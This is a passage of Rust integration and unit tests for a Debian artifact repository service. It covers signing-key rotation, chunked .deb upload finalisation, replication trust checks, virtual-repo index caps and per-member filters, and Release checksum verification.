        let msg = CleartextSignedMessage::from_string(&inrelease).unwrap().0;
        for pem in [&key.public_key_pem, &new.public_key_pem] {
            msg.verify(&SignedPublicKey::from_string(pem).unwrap().0)
                .expect("each key alone verifies the dual-signed InRelease");
        }
        assert_eq!(detached_sigs(&fetch("dists/bookworm/Release.gpg").await), 2);
        assert_eq!(keys(&fetch("gpg-key.asc").await), 2);
        assert_eq!(keys(&fetch("dists/bookworm/gpg-key.asc").await), 2);

        // Revoking the predecessor ends the overlap on the next request.
        svc.revoke_key(key.id, None).await.expect("revoke");
        assert_eq!(inrelease_sigs(&fetch("dists/bookworm/InRelease").await), 1);
        assert_eq!(keys(&fetch("gpg-key.asc").await), 1);

        f.teardown().await;
    }

    /// #1846: a `.deb` pushed through the generic chunked flow
    /// (`/api/v1/uploads`) gets the native finalize: the control-derived
    /// `name`/`version`, the `artifact_metadata` control document and the
    /// catalog row. Before the fix the row was named after the file, its
    /// version was the pool directory segment, and `Packages` fell back to
    /// the file name with "No description available" and no `Depends`.
    #[tokio::test]
    async fn chunked_deb_upload_runs_native_finalize_1846() {
        let Some(f) = tdh::Fixture::setup("local", "debian").await else {
            return;
        };
        let (package, version, arch) = ("ak-chunked-deb", "2.0.1-1", "amd64");
        let deb = minimal_deb(package, version, arch, "chunked Debian package");
        let path = format!("pool/main/a/{package}/{package}_{version}_{arch}.deb");
        let mut events = f.state.event_bus.subscribe();
        let (status, body) = f
            .chunked_upload(&path, &deb, serde_json::json!({}), false)
            .await;
        assert_eq!(
            status,
            StatusCode::OK,
            "chunked completion failed: {}",
            String::from_utf8_lossy(&body)
        );
        // The catalog write is silent: completion emits its one
        // `artifact.uploaded` itself (#3939), so the finalize must not add one.
        tdh::assert_one_artifact_uploaded_event(
            &mut events,
            f.repo_id,
            tdh::artifact_id_at(&f.pool, f.repo_id, &path).await,
        );

        let (artifact_id, name, row_version): (uuid::Uuid, String, Option<String>) =
            sqlx::query_as(
                "SELECT id, name, version FROM artifacts \
                 WHERE repository_id = $1 AND path = $2 AND is_deleted = false",
            )
            .bind(f.repo_id)
            .bind(&path)
            .fetch_one(&f.pool)
            .await
            .expect("chunked artifact row");
        assert_eq!(name, package, "named by the control Package, not the file");
        assert_eq!(row_version.as_deref(), Some(version));

        let (format, metadata): (String, serde_json::Value) =
            sqlx::query_as("SELECT format, metadata FROM artifact_metadata WHERE artifact_id = $1")
                .bind(artifact_id)
                .fetch_one(&f.pool)
                .await
                .expect("chunked upload must write the debian artifact_metadata row");
        assert_eq!(format, "debian");
        assert_eq!(metadata["component"], "main");
        assert_eq!(metadata["control"]["package"], package);
        assert_eq!(metadata["control"]["depends"][0], "libc6 (>= 2.36)");

        let catalog: (String, Option<serde_json::Value>) = sqlx::query_as(
            "SELECT version, metadata FROM packages WHERE repository_id = $1 AND name = $2",
        )
        .bind(f.repo_id)
        .bind(package)
        .fetch_one(&f.pool)
        .await
        .expect("catalog row");
        assert_eq!(catalog.0, version);
        assert_eq!(catalog.1.expect("catalog metadata")["component"], "main");

        let (status, packages_body) = tdh::send(
            f.router_with_auth(super::router()),
            tdh::get(format!(
                "/{}/dists/bookworm/main/binary-amd64/Packages",
                f.repo_key
            )),
        )
        .await;
        assert_eq!(status, StatusCode::OK);
        let packages_text = String::from_utf8(packages_body.to_vec()).unwrap();
        assert!(packages_text.contains(&format!("Package: {package}\n")));
        assert!(packages_text.contains("Depends: libc6 (>= 2.36)\n"));
        assert!(
            packages_text.contains("Description: chunked Debian package\n"),
            "Packages must render the control description: {packages_text}"
        );

        f.teardown().await;
    }

    /// #1846: a chunked `.deb` whose control file disagrees with its file name
    /// is refused with 400, as the native route refuses it, and nothing is
    /// stored.
    #[tokio::test]
    async fn chunked_deb_with_mismatched_control_is_rejected_1846() {
        let Some(f) = tdh::Fixture::setup("local", "debian").await else {
            return;
        };
        let deb = minimal_deb("ak-other-name", "1.0", "amd64", "mismatched");
        let path = "pool/main/a/ak-named/ak-named_1.0_amd64.deb";
        let (status, body) = f
            .chunked_upload(path, &deb, serde_json::json!({}), false)
            .await;
        assert_eq!(status, StatusCode::BAD_REQUEST);
        assert!(
            String::from_utf8_lossy(&body).contains("Package name mismatch"),
            "{}",
            String::from_utf8_lossy(&body)
        );
        let rows: i64 =
            sqlx::query_scalar("SELECT COUNT(*) FROM artifacts WHERE repository_id = $1")
                .bind(f.repo_id)
                .fetch_one(&f.pool)
                .await
                .unwrap();
        assert_eq!(rows, 0, "a refused package leaves no artifact row");
        use sha2::{Digest, Sha256};
        let key = ArtifactService::storage_key_from_checksum(&hex::encode(Sha256::digest(&deb)));
        assert!(
            !f.storage_dir.join(key).exists(),
            "a refused package stores nothing at its content key"
        );
        f.teardown().await;
    }

    /// Chunked upload of a `.deb` whose control (`ak-src`) disagrees with its
    /// file name, as a replication session carrying the source row's metadata.
    async fn replicated_mismatched_deb(
        f: &tdh::Fixture,
        auth: AuthExtension,
    ) -> (StatusCode, Bytes) {
        let deb = minimal_deb("ak-src", "1.0", "amd64", "replicated");
        let extra = serde_json::json!({
            "artifact_name": "ak-replica",
            "artifact_version": "1.0",
            "artifact_metadata_format": "debian",
            "artifact_metadata": {"format": "debian", "source": "replica-row"},
        });
        f.chunked_upload_as(
            auth,
            "pool/main/a/ak-replica/ak-replica_1.0_amd64.deb",
            &deb,
            extra,
            true,
        )
        .await
    }

    /// #1846: a TRUSTED replication session (admin) brings the source row's
    /// metadata, so the native finalize is skipped: the session metadata is
    /// kept and the package is not re-validated.
    #[tokio::test]
    async fn trusted_replication_skips_chunked_deb_finalize_1846() {
        let Some(f) = tdh::Fixture::setup("local", "debian").await else {
            return;
        };
        let (status, body) =
            replicated_mismatched_deb(&f, tdh::admin_auth(f.user_id, &f.username)).await;
        assert_eq!(status, StatusCode::OK, "{}", String::from_utf8_lossy(&body));
        let (name, metadata): (String, serde_json::Value) = sqlx::query_as(
            "SELECT a.name, am.metadata FROM artifacts a \
             JOIN artifact_metadata am ON am.artifact_id = a.id \
             WHERE a.repository_id = $1",
        )
        .bind(f.repo_id)
        .fetch_one(&f.pool)
        .await
        .expect("replicated row with metadata");
        assert_eq!(name, "ak-replica", "the session's coordinates are kept");
        assert_eq!(
            metadata["source"], "replica-row",
            "session metadata is kept"
        );
        f.teardown().await;
    }

    /// #1846: the replication header alone is client-set, so an ordinary
    /// user's "replication" session still gets the native finalize and its
    /// mismatched package is still refused.
    #[tokio::test]
    async fn untrusted_replication_still_runs_chunked_deb_finalize_1846() {
        let Some(f) = tdh::Fixture::setup("local", "debian").await else {
            return;
        };
        let (status, body) =
            replicated_mismatched_deb(&f, tdh::make_auth(f.user_id, &f.username)).await;
        assert_eq!(
            status,
            StatusCode::BAD_REQUEST,
            "{}",
            String::from_utf8_lossy(&body)
        );
        f.teardown().await;
    }

    #[test]
    fn staged_package_target_accepts_only_pool_packages_1846() {
        assert_eq!(
            staged_package_target("pool/main/h/hello/hello_1.0_amd64.deb"),
            Some(("main", "h/hello/hello_1.0_amd64.deb"))
        );
        assert_eq!(
            staged_package_target("pool/contrib/x_1_all.udeb"),
            Some(("contrib", "x_1_all.udeb"))
        );
        assert_eq!(
            staged_package_target("pool/main/h/hello/hello.tar.gz"),
            None
        );
        assert_eq!(
            staged_package_target("dists/main/hello_1.0_amd64.deb"),
            None
        );
        assert_eq!(staged_package_target("pool//hello_1.0_amd64.deb"), None);
        assert_eq!(staged_package_target("pool/hello_1.0_amd64.deb"), None);
        assert_eq!(
            package_coordinates_from_path("pool/main/h/hello/hello_1.0-2_amd64.deb"),
            Some(("hello".to_string(), "1.0-2".to_string()))
        );
        assert_eq!(package_coordinates_from_path("pool/main/notadeb.deb"), None);
    }

    /// #1846: the staged read seeks past members ahead of `control.tar`
    /// (here a large one) and returns only the head through the control
    /// member, which still parses; a package without one, or not an ar
    /// archive at all, is an error.
    #[tokio::test]
    async fn read_deb_head_reads_only_through_the_control_member_1846() {
        let dir = tempfile::tempdir().unwrap();
        let control = "Package: big\nVersion: 1\nArchitecture: all\nDescription: d\n";
        let mut deb = b"!<arch>\n".to_vec();
        append_ar_member(&mut deb, "debian-binary", b"2.0\n");
        append_ar_member(&mut deb, "_gpgbuilder", &vec![7u8; 300_001]);
        append_ar_member(&mut deb, "control.tar.gz", &control_tar_gz(control));
        append_ar_member(&mut deb, "data.tar.gz", &vec![0u8; 500_000]);
        let file = dir.path().join("big_1_all.deb");
        std::fs::write(&file, &deb).unwrap();

        let head = read_deb_head(&file).await.expect("control member found");
        assert!(head.len() < 10_000, "only the control member is read");
        let parsed = DebianHandler::extract_control(&head).expect("head parses");
        assert_eq!(parsed.package, "big");

        let staged = finalize_from_staged("pool/main/b/big/big_1_all.deb", &file)
            .await
            .expect("valid package")
            .expect("pool package is finalized");
        assert_eq!(staged.upload.control.package, "big");
        assert!(finalize_from_staged("pool/main/b/big/big.tar.gz", &file)
            .await
            .expect("not a package")
            .is_none());

        let mut no_control = b"!<arch>\n".to_vec();
        append_ar_member(&mut no_control, "debian-binary", b"2.0\n");
        std::fs::write(&file, &no_control).unwrap();
        assert!(read_deb_head(&file).await.is_err());
        let err = finalize_from_staged("pool/main/b/big/big_1_all.deb", &file)
            .await
            .err()
            .expect("no control.tar is refused");
        assert!(err.contains("control.tar not found"), "{err}");

        std::fs::write(&file, b"plain text, not a package").unwrap();
        assert!(read_deb_head(&file).await.is_err());
    }
}

// ---------------------------------------------------------------------------
// Virtual `dists/` member-iteration error propagation + large-index cap (#2267,
// #2278). These exercise `try_virtual_dists`:
//   * a >8 MiB Packages.xz now succeeds (LARGE_METADATA_MAX_BYTES ceiling) and
//     is served/cached instead of tripping the old 8 MiB DEFAULT cap (502);
//   * a genuine non-404 upstream failure is SURFACED to the client rather than
//     swallowed via `Err(_) => continue` into an `Ok(None)` that fell through
//     to an empty local-DB 200 (`apt`'s "File has unexpected size");
//   * a 404 member is still skipped so the caller can fall through to the
//     local-DB (hosted) path or the next mirror.
#[cfg(ak_test_shard = "handlers-1")]
#[cfg(test)]
mod virtual_dists_cap_tests {
    use super::*;
    use crate::api::handlers::test_db_helpers as tdh;
    use uuid::Uuid;
    use wiremock::matchers::{method, path as wm_path};
    use wiremock::{Mock, MockServer, ResponseTemplate};

    const DIST: &str = "trixie";
    const PKG_PATH: &str = "dists/trixie/main/binary-amd64/Packages.xz";

    /// Insert a Remote Debian repo pointing at `upstream_url`. Returns its id.
    async fn insert_remote_debian_member(
        pool: &sqlx::PgPool,
        storage_path: &str,
        upstream_url: &str,
    ) -> Uuid {
        let member_id = Uuid::new_v4();
        let member_key = format!("dbg-mem-{}", member_id.simple());
        sqlx::query(
            "INSERT INTO repositories (id, key, name, storage_path, repo_type, format, upstream_url) \
             VALUES ($1, $2, $3, $4, 'remote'::repository_type, 'debian'::repository_format, $5)",
        )
        .bind(member_id)
        .bind(&member_key)
        .bind(&member_key)
        .bind(storage_path)
        .bind(upstream_url)
        .execute(pool)
        .await
        .expect("insert remote member");
        member_id
    }

    /// Insert a Virtual Debian repo and enrol `members` (as `(id, priority)`).
    /// Returns `(virtual_id, virtual_key)`.
    async fn insert_virtual_debian(
        pool: &sqlx::PgPool,
        storage_path: &str,
        members: &[(Uuid, i32)],
    ) -> (Uuid, String) {
        let virtual_id = Uuid::new_v4();
        let virtual_key = format!("dbg-virt-{}", virtual_id.simple());
        sqlx::query(
            "INSERT INTO repositories (id, key, name, storage_path, repo_type, format) \
             VALUES ($1, $2, $3, $4, 'virtual'::repository_type, 'debian'::repository_format)",
        )
        .bind(virtual_id)
        .bind(&virtual_key)
        .bind(&virtual_key)
        .bind(storage_path)
        .execute(pool)
        .await
        .expect("insert virtual repo");
        for (member_id, priority) in members {
            sqlx::query(
                "INSERT INTO virtual_repo_members (virtual_repo_id, member_repo_id, priority) \
                 VALUES ($1, $2, $3)",
            )
            .bind(virtual_id)
            .bind(member_id)
            .bind(priority)
            .execute(pool)
            .await
            .expect("insert virtual member");
            // These fixtures probe ANONYMOUSLY and the dists walk is
            // caller-authorized since #3323, so publish the member: the subject
            // of the suite is the metadata cap / member dist-filter behaviour,
            // not authorization.
            crate::api::handlers::test_db_helpers::publish_repo(pool, *member_id).await;
        }
        (virtual_id, virtual_key)
    }

    /// Set a member's P2 Debian proxy filter (dist/component/arch allowlist).
    async fn set_member_debian_filter(pool: &sqlx::PgPool, member_id: Uuid, json: &str) {
        sqlx::query(
            "INSERT INTO repository_config (repository_id, key, value) VALUES ($1, $2, $3)",
        )
        .bind(member_id)
        .bind(DEBIAN_CONFIG_KEY)
        .bind(json)
        .execute(pool)
        .await
        .expect("insert member debian filter");
    }

    /// Insert a Remote Debian repo pointing at `upstream_url` and enrol it as a
    /// member of a fresh Virtual repo. Returns `(virtual_id, virtual_key,
    /// member_id)`; callers clean up via [`cleanup`].
    async fn virtual_with_remote_member(
        pool: &sqlx::PgPool,
        storage_path: &str,
        upstream_url: &str,
    ) -> (Uuid, String, Uuid) {
        let member_id = insert_remote_debian_member(pool, storage_path, upstream_url).await;
        let (virtual_id, virtual_key) =
            insert_virtual_debian(pool, storage_path, &[(member_id, 1)]).await;
        (virtual_id, virtual_key, member_id)
    }

    async fn cleanup(pool: &sqlx::PgPool, virtual_id: Uuid, member_id: Uuid) {
        cleanup_members(pool, virtual_id, &[member_id]).await;
    }

    async fn insert_local_debian_member(pool: &sqlx::PgPool, storage_path: &str) -> Uuid {
        let member_id = Uuid::new_v4();
        let member_key = format!("dbg-loc-{}", member_id.simple());
        sqlx::query(
            "INSERT INTO repositories (id, key, name, storage_path, repo_type, format) \
             VALUES ($1, $2, $3, $4, 'local'::repository_type, 'debian'::repository_format)",
        )
        .bind(member_id)
        .bind(&member_key)
        .bind(&member_key)
        .bind(storage_path)
        .execute(pool)
        .await
        .expect("insert local member");
        member_id
    }

    async fn insert_deb(pool: &sqlx::PgPool, repo_id: Uuid, path: &str, sha: char) {
        let filename = path.rsplit('/').next().unwrap();
        sqlx::query(
            "INSERT INTO artifacts (repository_id, path, name, version, size_bytes, \
             checksum_sha256, content_type, storage_key) \
             VALUES ($1, $2, $3, '1.0', 10, repeat($4, 64), $5, $2)",
        )
        .bind(repo_id)
        .bind(path)
        .bind(filename.split('_').next().unwrap())
        .bind(sha.to_string())
        .bind(DEBIAN_BINARY_CONTENT_TYPE)
        .execute(pool)
        .await
        .expect("insert deb");
    }

    async fn anon_get(state: &SharedState, key: &str, path: &str) -> (StatusCode, String) {
        let (status, body) = tdh::send(
            tdh::router_anon(super::router(), state.clone()),
            tdh::get(format!("/{key}/dists/{DIST}/{path}")),
        )
        .await;
        (status, String::from_utf8_lossy(&body).into_owned())
    }

    /// #6548: a Virtual whose members are all Local served an empty Packages
    /// index (and a Release vouching for it), built from the Virtual's own
    /// artifact rows. It now lists every readable Local member's packages, the
    /// first member's copy of a shared pool path, and drops a member the caller
    /// cannot read
    #[tokio::test]
    async fn local_only_virtual_serves_its_members_packages_6548() {
        let Some(pool) = tdh::try_pool().await else {
            return;
        };
        let tmp = std::env::temp_dir().join(format!("dbg-6548-{}", Uuid::new_v4()));
        std::fs::create_dir_all(&tmp).expect("tmp");
        let root = tmp.to_str().unwrap();
        let state = tdh::build_state(pool.clone(), root);

        let a = insert_local_debian_member(&pool, root).await;
        let b = insert_local_debian_member(&pool, root).await;
        let hidden = insert_local_debian_member(&pool, root).await;
        insert_deb(
            &pool,
            a,
            "pool/main/a/alpha6548/alpha6548_1.0_amd64.deb",
            'a',
        )
        .await;
        insert_deb(
            &pool,
            a,
            "pool/main/s/shared6548/shared6548_1.0_amd64.deb",
            'a',
        )
        .await;
        insert_deb(&pool, b, "pool/main/b/beta6548/beta6548_1.0_amd64.deb", 'b').await;
        insert_deb(
            &pool,
            b,
            "pool/main/s/shared6548/shared6548_1.0_amd64.deb",
            'b',
        )
        .await;
        insert_deb(
            &pool,
            hidden,
            "pool/main/h/hidden6548/hidden6548_1.0_amd64.deb",
            'c',
        )
        .await;
        let (virtual_id, virtual_key) =
            insert_virtual_debian(&pool, root, &[(a, 1), (b, 2), (hidden, 3)]).await;
        sqlx::query("UPDATE repositories SET is_public = false WHERE id = $1")
            .bind(hidden)
            .execute(&pool)
            .await
            .unwrap();
        // B's copy of the shared path records no version: still one stanza
        sqlx::query("UPDATE artifacts SET version = NULL WHERE repository_id = $1 AND path LIKE '%shared6548%'")
            .bind(b)
            .execute(&pool)
            .await
            .unwrap();

        let packages_path = "main/binary-amd64/Packages";
        let (status, packages) = anon_get(&state, &virtual_key, packages_path).await;
        let (_, release) = anon_get(&state, &virtual_key, "Release").await;

        let (empty_id, empty_key) = insert_virtual_debian(&pool, root, &[]).await;
        let (empty_status, empty_body) = anon_get(&state, &empty_key, packages_path).await;

        cleanup_members(&pool, virtual_id, &[a, b, hidden]).await;
        cleanup_members(&pool, empty_id, &[]).await;
        let _ = std::fs::remove_dir_all(&tmp);

        assert_eq!(status, StatusCode::OK);
        assert!(packages.contains("Package: alpha6548"), "{packages}");
        assert!(packages.contains("Package: beta6548"), "{packages}");
        assert!(
            !packages.contains("hidden6548"),
            "unreadable member leaked: {packages}"
        );
        assert_eq!(
            packages.matches("Package: shared6548").count(),
            1,
            "{packages}"
        );
        assert!(
            packages.contains(&format!("SHA256: {}", "a".repeat(64))),
            "{packages}"
        );
        assert_eq!(
            packages.matches(&"b".repeat(64)).count(),
            1,
            "only beta is B's: {packages}"
        );
        let digest = hex::encode(<sha2::Sha256 as sha2::Digest>::digest(packages.as_bytes()));
        assert!(
            release.contains(&format!(
                "{digest} {} main/binary-amd64/Packages",
                packages.len()
            )),
            "Release must vouch for the served index: {release}"
        );
        assert_eq!(
            empty_status,
            StatusCode::NOT_FOUND,
            "no member must not sign an empty index"
        );
        assert!(
            empty_body.contains(proxy_helpers::NO_ACCESSIBLE_MEMBERS_MSG),
            "{empty_body}"
        );
    }

    async fn cleanup_members(pool: &sqlx::PgPool, virtual_id: Uuid, members: &[Uuid]) {
        let _ = sqlx::query("DELETE FROM repository_config WHERE repository_id = ANY($1)")
            .bind(members)
            .execute(pool)
            .await;
        let _ = sqlx::query("DELETE FROM virtual_repo_members WHERE virtual_repo_id = $1")
            .bind(virtual_id)
            .execute(pool)
            .await;
        let mut ids = members.to_vec();
        ids.push(virtual_id);
        let _ = sqlx::query("DELETE FROM repositories WHERE id = ANY($1)")
            .bind(ids)
            .execute(pool)
            .await;
    }

    // A 9 MiB Packages.xz — above the 8 MiB DEFAULT ceiling that used to 502 —
    // is fetched, served 200, and cached (second call issues no second upstream
    // request). Proves the DEFAULT->LARGE (128 MiB) tier switch for dists.
    #[tokio::test]
    #[allow(clippy::disallowed_methods)] // to_bytes on a bounded in-memory test body
    async fn large_packages_index_above_default_cap_succeeds_and_caches() {
        let Some(pool) = tdh::try_pool().await else {
            return;
        };
        let body = vec![0x5au8; 9 * 1024 * 1024];
        assert!(
            body.len() > proxy_helpers::DEFAULT_METADATA_MAX_BYTES
                && body.len() < proxy_helpers::LARGE_METADATA_MAX_BYTES,
            "fixture must straddle DEFAULT and LARGE so success implies the LARGE tier",
        );
        let server = MockServer::start().await;
        Mock::given(method("GET"))
            .and(wm_path(format!("/{PKG_PATH}")))
            .respond_with(ResponseTemplate::new(200).set_body_bytes(body.clone()))
            .mount(&server)
            .await;

        let tmp = std::env::temp_dir().join(format!("dbg-cap-{}", Uuid::new_v4()));
        std::fs::create_dir_all(&tmp).expect("tmp");
        let root = tmp.to_str().unwrap();
        let proxy = tdh::build_proxy_service_with_fs(pool.clone(), root);
        let state = tdh::build_state_with_proxy(pool.clone(), root, proxy);
        let (virtual_id, virtual_key, member_id) =
            virtual_with_remote_member(&pool, root, &server.uri()).await;

        let first = try_virtual_dists(
            &state,
            None,
            virtual_id,
            &virtual_key,
            DIST,
            PKG_PATH,
            "application/octet-stream",
        )
        .await;
        let second = try_virtual_dists(
            &state,
            None,
            virtual_id,
            &virtual_key,
            DIST,
            PKG_PATH,
            "application/octet-stream",
        )
        .await;

        cleanup(&pool, virtual_id, member_id).await;
        let hits = server.received_requests().await.unwrap().len();
        let _ = std::fs::remove_dir_all(&tmp);

        let resp = first
            .expect("large index must not error")
            .expect("large index must resolve via the remote member");
        assert_eq!(resp.status(), StatusCode::OK);
        let got = axum::body::to_bytes(resp.into_body(), usize::MAX)
            .await
            .expect("body");
        assert_eq!(got.len(), body.len(), "full 9 MiB body must be served");
        assert!(
            second.is_ok_and(|o| o.is_some()),
            "second read must still resolve",
        );
        assert_eq!(hits, 1, "second read must be served warm from cache");
    }

    // A genuine non-404 upstream failure (here a 5xx that folds to 502/503) must
    // SURFACE as an Err so the client sees the real cause — not be swallowed into
    // `Ok(None)` and rendered as an empty 200 (the #2278 `apt` size-mismatch bug).
    #[tokio::test]
    async fn upstream_failure_surfaces_instead_of_empty_200() {
        let Some(pool) = tdh::try_pool().await else {
            return;
        };
        let server = MockServer::start().await;
        Mock::given(method("GET"))
            .and(wm_path(format!("/{PKG_PATH}")))
            .respond_with(ResponseTemplate::new(500))
            .mount(&server)
            .await;

        let tmp = std::env::temp_dir().join(format!("dbg-502-{}", Uuid::new_v4()));
        std::fs::create_dir_all(&tmp).expect("tmp");
        let root = tmp.to_str().unwrap();
        let proxy = tdh::build_proxy_service_with_fs(pool.clone(), root);
        let state = tdh::build_state_with_proxy(pool.clone(), root, proxy);
        let (virtual_id, virtual_key, member_id) =
            virtual_with_remote_member(&pool, root, &server.uri()).await;

        let out = try_virtual_dists(
            &state,
            None,
            virtual_id,
            &virtual_key,
            DIST,
            PKG_PATH,
            "application/octet-stream",
        )
        .await;

        cleanup(&pool, virtual_id, member_id).await;
        let _ = std::fs::remove_dir_all(&tmp);

        let resp = out.expect_err(
            "a genuine upstream failure must surface as Err, not be masked into Ok(None)/empty-200",
        );
        assert!(
            resp.status().is_server_error(),
            "the real upstream failure status must reach the client, got {}",
            resp.status(),
        );
    }

    // A member that 404s for the path is skipped (the file genuinely is not
    // there), so the dispatcher returns Ok(None) and the caller falls through to
    // the local-DB / next-mirror path. This is the arm that must NOT be treated
    // as a hard failure — the discriminator only surfaces non-404 errors.
    #[tokio::test]
    async fn missing_member_file_falls_through_to_none() {
        let Some(pool) = tdh::try_pool().await else {
            return;
        };
        let server = MockServer::start().await;
        Mock::given(method("GET"))
            .and(wm_path(format!("/{PKG_PATH}")))
            .respond_with(ResponseTemplate::new(404))
            .mount(&server)
            .await;

        let tmp = std::env::temp_dir().join(format!("dbg-404-{}", Uuid::new_v4()));
        std::fs::create_dir_all(&tmp).expect("tmp");
        let root = tmp.to_str().unwrap();
        let proxy = tdh::build_proxy_service_with_fs(pool.clone(), root);
        let state = tdh::build_state_with_proxy(pool.clone(), root, proxy);
        let (virtual_id, virtual_key, member_id) =
            virtual_with_remote_member(&pool, root, &server.uri()).await;

        let out = try_virtual_dists(
            &state,
            None,
            virtual_id,
            &virtual_key,
            DIST,
            PKG_PATH,
            "application/octet-stream",
        )
        .await;

        cleanup(&pool, virtual_id, member_id).await;
        let _ = std::fs::remove_dir_all(&tmp);

        assert!(
            matches!(out, Ok(None)),
            "a 404 member must fall through to Ok(None), got {:?}",
            out.map(|o| o.map(|r| r.status())),
        );
    }

    // The change-detecting variant (Release/InRelease revalidation path) applies
    // the same NotFound-vs-real-error discrimination: a 5xx upstream surfaces as
    // an Err instead of `Ok(None)` (which would have fallen through to an empty
    // signed Release), while a 404 member is skipped.
    const INRELEASE_PATH: &str = "dists/trixie/InRelease";

    #[tokio::test]
    async fn detecting_change_upstream_failure_surfaces() {
        let Some(pool) = tdh::try_pool().await else {
            return;
        };
        let server = MockServer::start().await;
        Mock::given(method("GET"))
            .and(wm_path(format!("/{INRELEASE_PATH}")))
            .respond_with(ResponseTemplate::new(503))
            .mount(&server)
            .await;

        let tmp = std::env::temp_dir().join(format!("dbg-dc502-{}", Uuid::new_v4()));
        std::fs::create_dir_all(&tmp).expect("tmp");
        let root = tmp.to_str().unwrap();
        let proxy = tdh::build_proxy_service_with_fs(pool.clone(), root);
        let state = tdh::build_state_with_proxy(pool.clone(), root, proxy);
        let (virtual_id, virtual_key, member_id) =
            virtual_with_remote_member(&pool, root, &server.uri()).await;

        let out = try_virtual_dists_detecting_change(
            &state,
            None,
            virtual_id,
            &virtual_key,
            DIST,
            INRELEASE_PATH,
            "application/octet-stream",
        )
        .await;

        cleanup(&pool, virtual_id, member_id).await;
        let _ = std::fs::remove_dir_all(&tmp);

        let resp = out.expect_err("a 5xx upstream must surface as Err, not empty Ok(None)");
        assert!(
            resp.status().is_server_error(),
            "real upstream failure status must reach the client, got {}",
            resp.status(),
        );
    }

    #[tokio::test]
    async fn detecting_change_missing_member_falls_through_to_none() {
        let Some(pool) = tdh::try_pool().await else {
            return;
        };
        let server = MockServer::start().await;
        Mock::given(method("GET"))
            .and(wm_path(format!("/{INRELEASE_PATH}")))
            .respond_with(ResponseTemplate::new(404))
            .mount(&server)
            .await;

        let tmp = std::env::temp_dir().join(format!("dbg-dc404-{}", Uuid::new_v4()));
        std::fs::create_dir_all(&tmp).expect("tmp");
        let root = tmp.to_str().unwrap();
        let proxy = tdh::build_proxy_service_with_fs(pool.clone(), root);
        let state = tdh::build_state_with_proxy(pool.clone(), root, proxy);
        let (virtual_id, virtual_key, member_id) =
            virtual_with_remote_member(&pool, root, &server.uri()).await;

        let out = try_virtual_dists_detecting_change(
            &state,
            None,
            virtual_id,
            &virtual_key,
            DIST,
            INRELEASE_PATH,
            "application/octet-stream",
        )
        .await;

        cleanup(&pool, virtual_id, member_id).await;
        let _ = std::fs::remove_dir_all(&tmp);

        assert!(
            matches!(out, Ok(None)),
            "a 404 member must fall through to Ok(None), got {:?}",
            out.map(|o| o.map(|r| r.status())),
        );
    }

    // -----------------------------------------------------------------------
    // #2727 — a Virtual Debian repo must apply EACH member's own P2
    // dist/component/arch allowlist before serving that member's content, so a
    // filtered-out distribution cannot be pulled through the virtual repo.
    // -----------------------------------------------------------------------

    /// The higher-priority member's filter EXCLUDES the requested distribution,
    /// while a lower-priority member allows it. The request must be served from
    /// the ALLOWING member, and the excluded member must never be contacted.
    ///
    /// Before the fix the virtual path never consulted a member's filter, so the
    /// higher-priority (excluded) member would serve the filtered-out dist:
    /// `denying_hits == 1` and the body would be `DENYING-MEMBER-BODY`. After the
    /// fix that member is skipped (deny) and the allowing member serves.
    #[tokio::test]
    #[allow(clippy::disallowed_methods)] // to_bytes on a bounded in-memory test body
    async fn virtual_member_filter_excludes_dist_skips_that_member() {
        let Some(pool) = tdh::try_pool().await else {
            return;
        };

        // Member A (priority 1, tried first): filter restricts to a DIFFERENT
        // distribution, so the requested `trixie` is denied for this member.
        let denying = MockServer::start().await;
        Mock::given(method("GET"))
            .and(wm_path(format!("/{PKG_PATH}")))
            .respond_with(
                ResponseTemplate::new(200).set_body_bytes(b"DENYING-MEMBER-BODY".to_vec()),
            )
            .mount(&denying)
            .await;

        // Member B (priority 2): no filter (allow all), so it serves `trixie`.
        let allowing = MockServer::start().await;
        let allow_body = b"ALLOWING-MEMBER-BODY".to_vec();
        Mock::given(method("GET"))
            .and(wm_path(format!("/{PKG_PATH}")))
            .respond_with(ResponseTemplate::new(200).set_body_bytes(allow_body.clone()))
            .mount(&allowing)
            .await;

        let tmp = std::env::temp_dir().join(format!("dbg-2727-{}", Uuid::new_v4()));
        std::fs::create_dir_all(&tmp).expect("tmp");
        let root = tmp.to_str().unwrap();
        let proxy = tdh::build_proxy_service_with_fs(pool.clone(), root);
        let state = tdh::build_state_with_proxy(pool.clone(), root, proxy);

        let member_a = insert_remote_debian_member(&pool, root, &denying.uri()).await;
        let member_b = insert_remote_debian_member(&pool, root, &allowing.uri()).await;
        // A is higher priority (1) than B (2), so A is tried first.
        let (virtual_id, virtual_key) =
            insert_virtual_debian(&pool, root, &[(member_a, 1), (member_b, 2)]).await;
        // Member A's allowlist EXCLUDES the requested `trixie`.
        set_member_debian_filter(&pool, member_a, r#"{"distribution_paths":["bookworm"]}"#).await;

        let out = try_virtual_dists(
            &state,
            None,
            virtual_id,
            &virtual_key,
            DIST,
            PKG_PATH,
            "application/octet-stream",
        )
        .await;

        let denying_hits = denying.received_requests().await.unwrap().len();
        let allowing_hits = allowing.received_requests().await.unwrap().len();

        cleanup_members(&pool, virtual_id, &[member_a, member_b]).await;
        let _ = std::fs::remove_dir_all(&tmp);

        let resp = out
            .expect("must not error")
            .expect("the allowing member must serve the request");
        assert_eq!(resp.status(), StatusCode::OK);
        let got = axum::body::to_bytes(resp.into_body(), usize::MAX)
            .await
            .expect("body");
        assert_eq!(
            got.as_ref(),
            allow_body.as_slice(),
            "content must come from the member whose filter allows `trixie`, not the excluded one",
        );
        assert_eq!(
            denying_hits, 0,
            "the member whose filter EXCLUDES `trixie` must never be fetched (P2 bypass #2727)",
        );
        assert_eq!(
            allowing_hits, 1,
            "the allowing member must be fetched exactly once",
        );
    }

    // -----------------------------------------------------------------------
    // #2459 remote-proxy integrity verification (pure helpers)
    // -----------------------------------------------------------------------

    fn release_table(path: &str, sha: &str, size: u64) -> HashMap<String, (String, u64)> {
        let mut m = HashMap::new();
        m.insert(path.to_string(), (sha.to_string(), size));
        m
    }

    #[test]
    fn test_verify_index_against_release_ok_on_match() {
        let content = b"Packages index body";
        let sha = hex::encode(Sha256::digest(content));
        let table = release_table("main/binary-amd64/Packages", &sha, content.len() as u64);
        assert_eq!(
            verify_index_against_release(&table, "main/binary-amd64/Packages", content),
            IndexVerification::Verified
        );
    }

    #[test]
    fn test_verify_index_against_release_err_on_sha_mismatch() {
        let content = b"poisoned body";
        // Correct size, wrong sha.
        let table = release_table(
            "main/binary-amd64/Packages",
            "0000000000000000000000000000000000000000000000000000000000000000",
            content.len() as u64,
        );
        assert_eq!(
